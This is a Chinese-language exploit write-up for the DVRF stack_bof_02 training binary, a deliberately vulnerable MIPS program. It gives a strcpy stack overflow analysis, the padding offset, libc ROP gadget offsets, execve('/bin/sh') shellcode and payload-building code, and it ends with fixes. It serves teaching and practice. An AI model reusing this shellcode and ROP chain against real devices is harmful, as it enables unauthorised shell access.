# DVRF stack_bof_02 漏洞分析报告

## 1. 概述

| 项目 | 详情 |
|------|------|
| 目标程序 | stack_bof_02 |
| 架构 | MIPS32 Little Endian |
| 漏洞类型 | 栈缓冲区溢出 |
| 严重程度 | Critical (CVSS 9.8) |
| CWE | CWE-121 (Stack-based Buffer Overflow) |

## 2. 漏洞详情

### 2.1 源码分析

```c
#include <string.h>
#include <stdio.h>
#include <stdlib.h>

int main(int argc, char **argv[]){
    char buf[500] ="\0";

    if (argc < 2){
        printf("Usage: stack_bof_01 <argument>\r\n-By b1ack0wl\r\n");
        exit(1);
    }

    printf("Welcome to the Second BoF exercise! You'll need Shellcode for this! ;)\r\n\r\n");
    strcpy(buf, argv[1]);  // 漏洞点: 无长度检查的strcpy

    printf("You entered %s \r\n", buf);
    printf("Try Again\r\n");

    return 0;
}
```

### 2.2 漏洞成因

**根本原因**: 第23行使用 `strcpy(buf, argv[1])` 将用户输入复制到500字节的栈缓冲区，未进行任何长度检查。

**危险函数**: `strcpy` 是典型的无边界检查字符串复制函数，当输入超过500字节时会溢出到栈上的其他数据，包括返回地址。

### 2.3 栈布局分析

```
栈结构:
+------------------+
|  返回地址 (ra)   |  <- $sp+532
+------------------+
|  其他保存寄存器  |
+------------------+
|      buf[500]    |  <- $sp+24 到 $sp+524
+------------------+
|   局部变量等     |  <- $sp+0
+------------------+

溢出偏移量计算:
- buf 起始位置: $sp+24
- 返回地址位置: $sp+532
- Padding = 532 - 24 = 508 bytes
```

## 3. 利用分析

### 3.1 利用策略

由于 MIPS 架构的特殊性，直接跳转到栈上执行 shellcode 需要处理 **cache incoherency** 问题。利用链如下：

```
1. 溢出覆盖返回地址
2. 构造ROP链调用 sleep(1) 刷新 cache
3. 获取栈地址
4. 跳转到栈上的 shellcode
5. 执行 execve("/bin/sh") 获取 shell
```

### 3.2 ROP Gadgets

从 libc 中提取的关键 gadgets：

| Gadget | 偏移 | 指令 | 用途 |
|--------|------|------|------|
| set_a0 | 0xE2660 | `li $a0,1; jalr $s2` | 设置 sleep 参数 |
| set_s2 | 0xB2EE8 | `lw $ra,52($sp); lw $s2,32($sp); jr $ra` | 从栈加载寄存器 |
| jr_t9_ra | 0x949EC | `move $t9,$s3; jalr $t9; lw $ra,0x34($sp); jr $ra` | 跳转并控制返回 |
| addiu_a1_sp | 0x95B74 | `addiu $a1,$sp,52; jalr $s5` | 获取栈地址 |
| jr_a1 | 0x12568C | `move $t9,$a1; jalr $t9` | 跳转到栈 |

### 3.3 Shellcode

MIPS Little Endian execve("/bin/sh") shellcode (48 bytes):

```asm
slti $a2, $zero, -1          # ff ff 06 28
lui $t7, 0x6962              # 62 69 0f 3c
ori $t7, $t7, 0x2f2f         # 2f 2f ef 35
sw $t7, -0xc($sp)            # f4 ff af af
lui $t6, 0x6873              # 73 68 0e 3c
ori $t6, $t6, 0x2f6e         # 6e 2f ce 35
sw $t6, -8($sp)              # f8 ff ae af
sw $zero, -4($sp)            # fc ff a0 af
addiu $a0, $sp, -0xc         # f4 ff a4 27
slti $a1, $zero, -1          # ff ff 05 28
addiu $v0, $zero, 0xfab      # ab 0f 02 24
syscall 0x40404              # 0c 01 01 01
```

## 4. PoC 代码

完整的利用脚本位于 `exploit.py`，核心 payload 构造：

```python
payload = b'A' * 508  # padding

# ROP 链第一阶段
payload += p32(set_s2_addr + libc_base)
payload += b'B' * 24
payload += b'1111'                              # s0
payload += b'2222'                              # s1
payload += p32(jr_t9_ra_addr + libc_base)       # s2
payload += p32(sleep_addr + libc_base)          # s3
payload += b'5555'                              # s4
payload += p32(jr_a1_addr + libc_base)          # s5
payload += b'7777'                              # s6
payload += p32(set_a0_addr + libc_base)         # ra

# ROP 链第二阶段
payload += b'C' * 0x34
payload += p32(addiu_a1_sp_addr + libc_base)
payload += b'D' * 52
payload += SHELLCODE
```

## 5. 运行环境要求

### 5.1 必需工具

- `qemu-mipsel-static`: MIPS 用户态模拟器
- `mipsel-linux-gnu-gcc`: MIPS 交叉编译器 (编译源码)
- `gdb-multiarch`: 多架构 GDB 调试器

### 5.2 安装命令

```bash
# 安装 QEMU
sudo apt-get install qemu-user-static

# 安装 MIPS 交叉编译器
sudo apt-get install gcc-mipsel-linux-gnu binutils-mipsel-linux-gnu

# 安装多架构 GDB
sudo apt-get install gdb-multiarch
```

### 5.3 编译目标程序

```bash
mipsel-linux-gnu-gcc -fno-stack-protector stack_bof_02.c -o stack_bof_02
```

## 6. 利用步骤

### 6.1 准备环境

```bash
# 创建 mipsel 目录并放置 libc
mkdir -p mipsel
# 复制 MIPS libc 到 mipsel 目录
```

### 6.2 执行利用

```bash
# 本地利用
python3 exploit.py --binary ./stack_bof_02

# 调试模式
python3 exploit.py --binary ./stack_bof_02 --debug
# 然后连接 GDB: gdb-multiarch ./stack_bof_02
# target remote 127.0.0.1:1234
```

## 7. 安全影响

| 影响类型 | 等级 | 描述 |
|----------|------|------|
| 机密性 | 高 | 可获取完全系统访问权限 |
| 完整性 | 高 | 可完全控制系统 |
| 可用性 | 高 | 可能导致服务崩溃 |

## 8. 修复建议

1. **使用安全函数**: 使用 `strncpy` 替代 `strcpy`，并正确设置长度限制
2. **启用栈保护**: 编译时添加 `-fstack-protector-strong`
3. **启用 NX**: 防止栈上代码执行
4. **启用 ASLR**: 增加地址预测难度

```bash
# 安全编译示例
mipsel-linux-gnu-gcc -fstack-protector-strong -z noexecstack -pie stack_bof_02.c -o stack_bof_02_safe
```

## 9. 参考资料

- [CWE-121: Stack-based Buffer Overflow](https://cwe.mitre.org/data/definitions/121.html)
- [DVRF Project](https://github.com/rapid7/embedded-tools/tree/master/datasets/exploits/DVRF)
- [MIPS ROP Exploitation](https://github.com/mipsrop/mipsrop)

---

**报告生成时间**: 2026-05-10
**分析工具**: AI Generated Exploit Analysis